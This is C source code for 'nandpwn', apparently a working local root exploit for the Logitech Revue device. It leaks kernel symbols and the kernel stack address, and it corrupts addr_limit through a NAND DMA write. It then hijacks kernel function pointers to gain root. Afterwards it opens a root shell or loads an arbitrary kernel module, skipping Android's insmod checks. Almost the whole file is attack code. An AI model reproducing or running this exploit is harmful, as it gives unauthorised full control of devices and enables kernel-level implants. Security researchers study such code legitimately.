/*
 * nandpwn
 * Logitech Revue local root exploit
 *
 * Dan Rosenberg (dan.j.rosenberg@gmail.com)
 *
 * Fixed: IRQ clear before DMA, int 0x80 only after clobber
 */

#define _GNU_SOURCE

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <limits.h>
#include <errno.h>
#include <syscall.h>
#include <sys/mman.h>

/* Offset from base of thread_info to addr_limit variable */
#define LIMIT_OFFSET 24

/* Offset from base of thread_info to restart_block fptr */
#define RESTART_OFFSET 28

/* Logitech Revue is 50/50 user/kernel */
#define PAGE_OFFSET 0x80000000

/* Offset in vdso to sysenter return address */
#define VDSO_OFFSET 0x424

typedef int __attribute__((regparm(3))) (* _commit_creds)(unsigned long cred);
typedef unsigned long __attribute__((regparm(3))) (* _prepare_kernel_cred)(unsigned long cred);
_commit_creds commit_creds;
_prepare_kernel_cred prepare_kernel_cred;

int fds[2];

/* Forward declarations */
int fake_sys(int sys, int arg1, int arg2, int arg3);
int clobber(unsigned long addr, unsigned int pageno);
int setup(void);
unsigned long get_kstack(void);

/* simple payload */
static int __attribute__((regparm(3))) getroot()
{

	commit_creds(prepare_kernel_cred(0));
	return 0;
}

unsigned long get_kernel_addr(char *name)
{

	FILE *f;
	unsigned long addr;
	char dummy;
	char sname[512];
	int ret;

	f = fopen("/proc/kallsyms", "r");
	if (f == NULL)
		return 0;

	ret = 0;
	while(ret != EOF) {
		ret = fscanf(f, "%p %c %s\n", (void **)&addr, &dummy, sname);
		if (!strcmp(name, sname)) {
			printf("[+] %s resolved to %p\n", name, (void *)addr);
			fclose(f);
			return addr;
		}
	}

	fclose(f);
	return 0;
}

/* We need to use int 0x80 instead of sysenter because we've
 * clobbered the sysenter_return function pointer */
int fake_sys(int sys, int arg1, int arg2, int arg3)
{

	int ret;

        asm(    "movl %1, %%eax;\n"
                "movl %2, %%ebx;\n"
                "movl %3, %%ecx;\n"
                "movl %4, %%edx;\n"
                "int $0x80;\n"
                "movl %%eax, %0;\n"
                : "=r"(ret)
                : "m"(sys), "m"(arg1), "m"(arg2), "m"(arg3)
                : "eax", "ebx", "ecx", "edx");

        return ret;

}

/* Trace fd: opened BEFORE DMA while kernel is clean, written
 * via fake_sys AFTER DMA. Each trace_mark() is write+fsync to a
 * separate file so stage markers survive even if stdout is lost. */
static int trace_fd = -1;

static void trace_mark(const char *s, int len)
{
	if (trace_fd >= 0) {
		fake_sys(__NR_write, trace_fd, (int)s, len);
		fake_sys(__NR_fsync, trace_fd, 0, 0);
	}
}

/* Write a string using only int 0x80 (safe after clobber).
 * fsync(1) after every write so redirected output reaches disk
 * before the next syscall can hit corrupted kernel state. */
static void safe_write(const char *s, int len)
{
	fake_sys(__NR_write, 1, (int)s, len);
	fake_sys(__NR_fsync, 1, 0, 0);
}

int getprivs(unsigned long kstack, unsigned long vdso)
{

	int ret;
	unsigned long target = kstack + RESTART_OFFSET;
	unsigned long vals[9];

	memset(vals, 0, sizeof(vals));

	vals[0] = (unsigned long)&getroot;
	vals[8] = vdso;

	/* Overwrite restart_block and sysenter_return function
	 * pointers */
	int wret, rret;
	trace_mark("pipe_write\n", 11);
	wret = fake_sys(__NR_write, fds[1], (int)&vals, 36);
	trace_mark("pipe_read\n", 10);
	rret = fake_sys(__NR_read, fds[0], (int)target, 36);

	if (rret != 36) {
		trace_mark("pipe_FAIL\n", 10);
		safe_write("[D] pipe read FAILED\n", 21);
		return -1;
	}

	trace_mark("restart_block_ok\n", 17);
	safe_write("[+] restart_block overwritten\n", 30);

	/* Trigger restart_syscall via int 0x80 */
	trace_mark("restart_syscall\n", 16);
	fake_sys(__NR_restart_syscall, 0, 0, 0);

	trace_mark("survived_restart\n", 17);
	safe_write("[*] survived restart\n", 21);

	return 0;

}

int main(int argc, char * argv[])
{

	int ret, i;
	unsigned long phys, kstack, vdso;

	/* Lock all pages in RAM so demand-paging never hits NAND
	 * during the exploit. Then wait for boot activity to settle. */
	{
		int ml = mlockall(MCL_CURRENT | MCL_FUTURE);
		printf("[D] mlockall=%d e=%d\n", ml, ml < 0 ? errno : 0);
		fflush(stdout);
	}

	/* Read our entire binary to warm the page cache. mlockall
	 * likely fails (Android RLIMIT_MEMLOCK ~64K < binary size).
	 * This ensures NO demand paging from NAND during exploit. */
	{
		int exefd = open("/proc/self/exe", O_RDONLY);
		if (exefd >= 0) {
			char waste[4096];
			int nb = 0;
			while (read(exefd, waste, 4096) > 0) nb++;
			close(exefd);
			printf("[D] warmed %d pages\n", nb);
		}
		fflush(stdout);
	}
	printf("[D] sleeping 20s...\n");
	fflush(stdout);
	sleep(20);
	/* Re-warm after sleep (pages may have been evicted) */
	{
		int exefd = open("/proc/self/exe", O_RDONLY);
		if (exefd >= 0) {
			char waste[4096];
			while (read(exefd, waste, 4096) > 0) {}
			close(exefd);
		}
	}
	printf("[D] awake\n");
	fflush(stdout);

	/* Resolve kernel symbols */
	commit_creds = (_commit_creds)get_kernel_addr("commit_creds");
	fflush(stdout);
	prepare_kernel_cred = (_prepare_kernel_cred)get_kernel_addr("prepare_kernel_cred");
	fflush(stdout);

	/* Read vdso base from /proc/self/auxv (AT_SYSINFO_EHDR=33).
	 * Avoids fgets demand-paging crash from /proc/self/maps. */
	{
		int auxfd;
		unsigned long auxv[2];
		vdso = 0;

		auxfd = open("/proc/self/auxv", O_RDONLY);
		if (auxfd < 0) {
			printf("[-] Failed to open auxv.\n");
			return -1;
		}
		while (read(auxfd, auxv, 8) == 8) {
			if (auxv[0] == 33) { /* AT_SYSINFO_EHDR */
				vdso = auxv[1];
				break;
			}
			if (auxv[0] == 32) { /* AT_SYSINFO (fallback) */
				vdso = auxv[1] & ~0xFFF;
			}
			if (auxv[0] == 0) break;
		}
		close(auxfd);
	}

	if (!vdso) {
		printf("[-] Failed to resolve vdso.\n");
		return -1;
	}

	printf("[*] Resolved vdso to %lx\n", vdso);
	fflush(stdout);

	vdso += VDSO_OFFSET;

	/* Setup for our leak */
	ret = setup();

	if(ret < 0) {
		printf("[*] Setup for kstack leak failed.\n");
		return -1;
	}

	printf("[D] step: kstack leak\n"); fflush(stdout);

	/* Get our kernel stack base address using libkstack */
	kstack = get_kstack();
	printf("[*] Kernel stack found at: %lx\n", kstack);
	fflush(stdout);

	phys = kstack - PAGE_OFFSET + LIMIT_OFFSET;

	printf("[*] Clobbering physical address %lx\n", phys);
	fflush(stdout);

	/* Allocate pipe BEFORE clobber (musl functions use SYSENTER
	 * which dies after clobber corrupts sysenter_return) */
	pipe(fds);

	/* Open trace file BEFORE DMA while kernel state is clean.
	 * O_SYNC forces each write to stable storage before returning,
	 * so kexec can't wipe unflushed page cache. */
	trace_fd = open("/data/local/tmp/nandpwn_trace.log",
			O_WRONLY | O_CREAT | O_TRUNC | O_SYNC, 0644);

	/* Pre-DMA canary: confirms write path works before clobber */
	if (trace_fd >= 0) {
		write(trace_fd, "pre_dma\n", 8);
		fsync(trace_fd);
	}

	/* Page 0x268c is erased (all 0xFF) — confirmed by scan.
	 * addr_limit becomes 0xFFFFFFFF = full kernel access.
	 * ONE DMA only: multiple NAND controller accesses crash the box. */
	clobber(phys, 0x268c);

	/* After DMA: only int 0x80 syscalls (SYSENTER return is corrupted).
	 * Go straight to getprivs — no probing. */
	trace_mark("post_dma\n", 9);
	safe_write("[D] post-DMA\n", 13);

	/* Quick uid sanity check right after DMA, before restart_block.
	 * Should still be shell (2000). If garbage, kernel is too broken. */
	{
		int pre_uid = fake_sys(__NR_getuid32, 0, 0, 0);
		trace_mark("pre_uid=", 8);
		{
			char ub[16]; int ui = 0;
			int v = pre_uid;
			if (v == 0) { ub[ui++] = '0'; }
			else {
				char tmp[12]; int ti = 0;
				while (v > 0) { tmp[ti++] = '0' + v % 10; v /= 10; }
				while (ti > 0) ub[ui++] = tmp[--ti];
			}
			ub[ui++] = '\n';
			trace_mark(ub, ui);
		}
	}

	trace_mark("getprivs_enter\n", 15);

	/* Get root */
	ret = getprivs(kstack, vdso);

	trace_mark("getprivs_done\n", 14);

	/* Check uid via int 0x80 */
	int uid = fake_sys(__NR_getuid32, 0, 0, 0);
	trace_mark("post_uid=", 9);
	{
		char ub[16]; int ui = 0;
		int v = uid;
		if (v == 0) { ub[ui++] = '0'; }
		else {
			char tmp[12]; int ti = 0;
			while (v > 0) { tmp[ti++] = '0' + v % 10; v /= 10; }
			while (ti > 0) ub[ui++] = tmp[--ti];
		}
		ub[ui++] = '\n';
		trace_mark(ub, ui);
	}

	if (uid == 0) {
		trace_mark("got_root\n", 9);
		safe_write("[+] Got root!\n", 14);

		/* Dump capabilities from /proc/self/status for diagnostics */
		{
			int sfd = fake_sys(__NR_open, (int)"/proc/self/status", 0, 0);
			if (sfd >= 0) {
				char sbuf[1024];
				int sn = fake_sys(__NR_read, sfd, (int)sbuf, 1023);
				fake_sys(__NR_close, sfd, 0, 0);
				if (sn > 0) {
					sbuf[sn] = 0;
					/* Find and print Uid, Gid, Cap lines */
					int si;
					for (si = 0; si < sn; si++) {
						int match = 0;
						if (si+3 < sn) {
							if (sbuf[si] == 'C' && sbuf[si+1] == 'a' && sbuf[si+2] == 'p')
								match = 1;
							if (sbuf[si] == 'U' && sbuf[si+1] == 'i' && sbuf[si+2] == 'd')
								match = 1;
							if (sbuf[si] == 'G' && sbuf[si+1] == 'i' && sbuf[si+2] == 'd')
								match = 1;
						}
						if (match) {
							int end = si;
							while (end < sn && sbuf[end] != '\n') end++;
							if (end < sn) end++;
							safe_write(&sbuf[si], end - si);
						}
					}
				}
			}
		}

		/* -m /path/to.ko [params]: load module via init_module(2)
		 * directly, bypassing Android's toolbox insmod which does
		 * its own userspace capability/uid checks.
		 *
		 * Minimal syscalls only: open .ko, read, init_module.
		 * Every extra syscall risks hitting corrupted kernel state. */
		if (argc > 2 && argv[1][0] == '-' && argv[1][1] == 'm') {
			char *ko_path = argv[2];
			char *ko_params = (argc > 3) ? argv[3] : "";
			int ko_len = 0;
			while (ko_path[ko_len]) ko_len++;

			char ko_buf[262144];

			trace_mark("module_open\n", 12);
			safe_write("[*] loading module: ", 20);
			safe_write(ko_path, ko_len);
			safe_write("\n", 1);

			int kofd = fake_sys(__NR_open, (int)ko_path, 0, 0);
			if (kofd < 0) {
				trace_mark("module_open_FAIL\n", 17);
				safe_write("[-] open .ko failed\n", 20);
				fake_sys(__NR_exit, 1, 0, 0);
			}

			trace_mark("module_reading\n", 15);
			int total = 0, n;
			do {
				n = fake_sys(__NR_read, kofd,
					     (int)(ko_buf + total),
					     262144 - total);
				if (n > 0) total += n;
			} while (n > 0 && total < 262144);
			fake_sys(__NR_close, kofd, 0, 0);

			{
				char nb[32];
				int ni = 0, t = total;
				if (t == 0) { nb[ni++] = '0'; }
				else {
					char tmp[16]; int ti = 0;
					while (t > 0) { tmp[ti++] = '0' + t % 10; t /= 10; }
					while (ti > 0) nb[ni++] = tmp[--ti];
				}
				safe_write("[*] read ", 9);
				safe_write(nb, ni);
				safe_write(" bytes\n", 7);
			}

			trace_mark("init_module_calling\n", 20);
			int mr = fake_sys(128, (int)ko_buf, total, (int)ko_params);
			trace_mark("init_module_returned=", 21);
			{
				char rb[16]; int ri = 0;
				int v = mr < 0 ? -mr : mr;
				if (mr < 0) { trace_mark("-", 1); }
				if (v == 0) { rb[ri++] = '0'; }
				else {
					char tmp[12]; int ti = 0;
					while (v > 0) { tmp[ti++] = '0' + v % 10; v /= 10; }
					while (ti > 0) rb[ri++] = tmp[--ti];
				}
				rb[ri++] = '\n';
				trace_mark(rb, ri);
			}
			if (mr == 0) {
				trace_mark("done\n", 5);
				safe_write("[+] module loaded\n", 18);
			} else {
				safe_write("[-] init_module = ", 18);
				char eb[16]; int ei = 0;
				int v = mr < 0 ? -mr : mr;
				if (mr < 0) { safe_write("-", 1); }
				if (v == 0) { eb[ei++] = '0'; }
				else {
					char tmp[16]; int ti = 0;
					while (v > 0) { tmp[ti++] = '0' + v % 10; v /= 10; }
					while (ti > 0) eb[ei++] = tmp[--ti];
				}
				safe_write(eb, ei);
				safe_write("\n", 1);
			}
			fake_sys(__NR_exit, mr != 0 ? 1 : 0, 0, 0);
		}

		/* Brief sleep before shell exec (not needed for -m) */
		{
			struct { long sec; long nsec; } ts = { 2, 0 };
			fake_sys(__NR_nanosleep, (int)&ts, 0, 0);
		}

		/* exec shell via int 0x80.
		 * If argv[1] given, pass it via sh -c (musl CRT opens
		 * /dev/null on fd 0 when adb closes it before exec). */
		{
			char *sh = "/system/bin/sh";
			char *argvp[4];
			char *envp[] = { (char *)0 };
			if (argc > 1) {
				argvp[0] = sh;
				argvp[1] = "-c";
				argvp[2] = argv[1];
				argvp[3] = (char *)0;
			} else {
				argvp[0] = sh;
				argvp[1] = (char *)0;
			}
			fake_sys(__NR_execve, (int)sh, (int)argvp, (int)envp);
		}

		safe_write("[-] Failed to spawn shell\n", 26);
	}

	safe_write("[-] Failed to get root.\n", 24);
	fake_sys(__NR_exit, 1, 0, 0);

	return 1;
}
